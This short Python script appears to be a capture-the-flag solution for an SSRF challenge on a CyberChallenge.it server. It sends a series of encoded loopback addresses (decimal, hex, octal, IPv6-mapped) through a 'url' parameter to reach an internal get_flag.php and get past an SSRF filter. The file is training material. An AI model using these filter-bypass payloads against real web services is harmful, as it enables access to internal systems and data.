import requests

variants = ["127.000.000.001", "2130706433", "localhost", "127.0.0.1", "0x7f000001", "127.0.0.01", "0177.0.0.01", "[::ffff:7f00:1]"]

for var in variants:
    r = requests.get(f"http://ssrf2.challs.cyberchallenge.it", params={"url":f"http://{var}/get_flag.php"})
    print(r.text)